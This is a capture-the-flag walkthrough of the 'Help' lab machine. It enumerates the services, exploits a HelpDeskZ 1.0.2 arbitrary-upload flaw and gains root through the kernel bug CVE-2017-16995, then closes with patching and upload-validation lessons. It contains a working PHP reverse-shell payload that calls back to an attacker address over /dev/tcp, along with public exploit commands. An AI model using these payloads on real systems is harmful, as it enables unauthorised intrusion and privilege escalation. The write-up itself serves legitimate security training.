---
title: "Help"
slug: "help"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "web-enumeration"
    label: "Web Enumeration"
  - id: "foothold-via-helpdeskz-file-upload"
    label: "Foothold via HelpDeskZ File Upload"
  - id: "user-flag"
    label: "User Flag"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I started with a service scan.

```
$ nmap 10.129.230.159 -sCV --min-rate=3000 --max-retries=3 -T4 -Pn
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-04 23:31 +0000
Nmap scan report for 10.129.230.159
Host is up (0.032s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 e5:bb:4d:9c:de:af:6b:bf:ba:8c:22:7a:d8:d7:43:28 (RSA)
|   256 d5:b0:10:50:74:86:a3:9f:c5:53:6f:3b:4a:24:61:19 (ECDSA)
|_  256 e2:1b:88:d3:76:21:d4:1e:38:15:4a:81:11:b7:99:07 (ED25519)
80/tcp   open  http    Apache httpd 2.4.18
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Did not follow redirect to http://help.htb/
3000/tcp open  http    Node.js Express framework
|_http-title: Site doesn't have a title (application/json; charset=utf-8).
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.06 seconds
```

> **Note:** This is an Ubuntu box running SSH, an Apache site redirecting to help.htb, and a Node.js API on 3000. The web server is the obvious first target.

I added the help.htb vhost to my hosts file.

```
$ echo '10.129.230.159    help.htb' | sudo tee -a /etc/hosts
```

## Web Enumeration

I fuzzed for directories, filtering out the 403s.

```
$ ffuf -w /usr/share/wordlists/dirb/common.txt -u http://help.htb/FUZZ -fc 403
<SNIP>
                        [Status: 200, Size: 11321, Words: 3503, Lines: 376, Duration: 53ms]
index.html              [Status: 200, Size: 11321, Words: 3503, Lines: 376, Duration: 27ms]
javascript              [Status: 301, Size: 309, Words: 20, Lines: 10, Duration: 29ms]
support                 [Status: 301, Size: 306, Words: 20, Lines: 10, Duration: 41ms]
:: Progress: [4614/4614] :: Job [1/1] :: 1282 req/sec :: Duration: [0:00:03] :: Errors: 0 ::
```

The `/support` directory runs HelpDeskZ, and its README revealed the exact version.

```
$ curl http://help.htb/support/README.md
![](/images/logo.png)

Version: 1.0.2 from 1st June 2015<br>
<SNIP>
```

searchsploit listed a matching unauthenticated file-upload exploit for that version.

```
$ searchsploit helpdeskz
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                                                                                            |  Path
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
HelpDeskZ 1.0.2 - Arbitrary File Upload                                                                                                                                                                   | php/webapps/40300.py
HelpDeskZ < 1.0.2 - (Authenticated) SQL Injection / Unauthorized File Download                                                                                                                            | php/webapps/41200.py
Helpdeskz v2.0.2 - Stored XSS                                                                                                                                                                             | php/webapps/52068.txt
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

Reading the exploit explained the bug: attachments are saved before the extension check, renamed to the MD5 of the filename plus the upload time.

```
$ searchsploit -x php/webapps/40300.py
<SNIP>
HelpDeskZ = v1.0.2 suffers from an unauthenticated shell upload vulnerability.

The software in the default configuration allows upload for .php-Files ( !! ). I think the developers thought it was no risk, because the filenames get obfuscated when they are uploaded. However, there is a weakness in the rename function of the uploaded file

$filename = md5($_FILES['attachment']['name'].time())...$ext;

So by guessing the time the file was uploaded, we can get RCE.
<SNIP>
```

## Foothold via HelpDeskZ File Upload

I created a PHP reverse shell to upload as a ticket attachment.

```
$ echo "<?php system('/bin/bash -c \"bash -i >& /dev/tcp/10.10.14.56/9001 0>&1\"'); ?>" > shell.php
```

I submitted a support ticket with `shell.php` as the attachment.

[![HelpDeskZ submit-ticket form with shell.php attached](/images/walkthroughs/help/ticket-form.png)](/images/walkthroughs/help/ticket-form.png)

The upload appeared to fail with "File is not allowed."

[![The ticket form showing a File is not allowed error](/images/walkthroughs/help/file-not-allowed.png)](/images/walkthroughs/help/file-not-allowed.png)

> **Note:** The rejection is cosmetic. HelpDeskZ writes the attachment to `support/uploads/tickets/` under its `md5(filename + time())` name before it ever validates the extension, so my shell is sitting on disk. The exploit recomputes that hash across a range of upload timestamps until it finds and requests the file.

Checking the HelpDeskZ source showed where attachments get written.

[![HelpDeskZ source on GitHub showing the uploads/tickets directory](/images/walkthroughs/help/helpdeskz-source.png)](/images/walkthroughs/help/helpdeskz-source.png)

I set up a listener on 9001.

```
$ nc -lnvp 9001
listening on [any] 9001 ...
```

Then I ran the exploit against the tickets upload directory with my filename.

```
$ python2 40300.py http://help.htb/support/uploads/tickets/ shell.php
Helpdeskz v1.0.2 - Unauthenticated shell upload exploit
```

The payload executed and I caught a shell as `help`.

```
connect to [10.10.14.56] from (UNKNOWN) [10.129.230.159] 38546
bash: cannot set terminal process group (742): Inappropriate ioctl for device
bash: no job control in this shell
help@help:/var/www/html/support/uploads/tickets$ whoami
help
```

Then I upgraded to a fully interactive TTY.

```
help@help:/var/www/html/support/uploads/tickets$ which python3
/usr/bin/python3
help@help:/var/www/html/support/uploads/tickets$ python3 -c 'import pty;pty.spawn("/bin/bash")'
help@help:/var/www/html/support/uploads/tickets$ ^Z
[1]+  Stopped                    nc -lnvp 9001
$ stty raw -echo;fg
nc -lnvp 9001
             export TERM=xterm
help@help:/var/www/html/support/uploads/tickets$
```

## User Flag

help's home directory held the user flag.

```
help@help:/var/www/html/support/uploads/tickets$ cat /home/help/user.txt
0d19************************670a
```

## Privilege Escalation

The host was running an old, out-of-support Ubuntu release.

```
help@help:/var/www/html/support/uploads/tickets$ cat /etc/os-release
NAME="Ubuntu"
VERSION="16.04.5 LTS (Xenial Xerus)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 16.04.5 LTS"
VERSION_ID="16.04"
HOME_URL="http://www.ubuntu.com/"
SUPPORT_URL="http://help.ubuntu.com/"
BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"
VERSION_CODENAME=xenial
UBUNTU_CODENAME=xenial
```

On top of an equally old kernel.

```
help@help:/var/www/html/support/uploads/tickets$ uname -r
4.4.0-116-generic
```

That kernel version has a well-known local privilege escalation.

[![Search results for the 4.4.0-116 kernel showing CVE-2017-16995](/images/walkthroughs/help/kernel-cve-search.png)](/images/walkthroughs/help/kernel-cve-search.png)

> **Note:** Ubuntu 16.04 / kernel 4.4.0-116 is affected by CVE-2017-16995, an eBPF sign-extension bug. The public exploit (EDB 44298) overwrites credentials to hand any local user a root shell.

I downloaded the exploit and served it over HTTP.

```
$ curl -s -O https://www.exploit-db.com/raw/44298 && python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

I pulled the exploit source onto the target with wget.

```
help@help:/var/www/html/support/uploads/tickets$ wget http://10.10.14.56:8000/44298.c -O exploit.c
--2026-11-06 03:31:29--  http://10.10.14.56:8000/44298.c
Connecting to 10.10.14.56:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 6021 (5.9K) [text/x-csrc]
Saving to: 'exploit.c'

exploit.c                                                  100%[========================================================================================================================================>]   5.88K  --.-KB/s    in 0.006s

2026-11-06 03:31:29 (932 KB/s) - 'exploit.c' saved [6021/6021]
```

Then compiled it with gcc.

```
help@help:/var/www/html/support/uploads/tickets$ gcc exploit.c -o exploit
```

Executing it spawned a root shell.

```
help@help:/var/www/html/support/uploads/tickets$ ./exploit
task_struct = ffff88003bb47000
uidptr = ffff88003d0e90c4
spawning root shell
root@help:/var/www/html/support/uploads/tickets# whoami
root
```

## Root Flag

With a root shell I read the final flag.

```
root@help:/var/www/html/support/uploads/tickets# cat /root/root.txt
9dc9************************ad3d
```

## Key Takeaways

**Unpatched third-party apps are a reliable way in.** An outdated HelpDeskZ build with a public arbitrary-upload exploit gave unauthenticated code execution. Known-vulnerable software should be patched or retired, and anything touching the internet belongs in a vulnerability-management cycle.

**Validate uploads before writing them, not after.** HelpDeskZ saved the attachment to disk and only then rejected the extension, leaving the shell reachable under a predictable name. Upload handlers must validate type and extension first, store files outside the web root, and never use a guessable naming scheme like `md5(name + time())`.

**Old kernels turn any foothold into root.** The box ran Ubuntu 16.04 on kernel 4.4.0-116, vulnerable to CVE-2017-16995, so a single compiled exploit escalated straight to root. Keeping kernels patched is the difference between a contained low-privilege shell and full compromise.
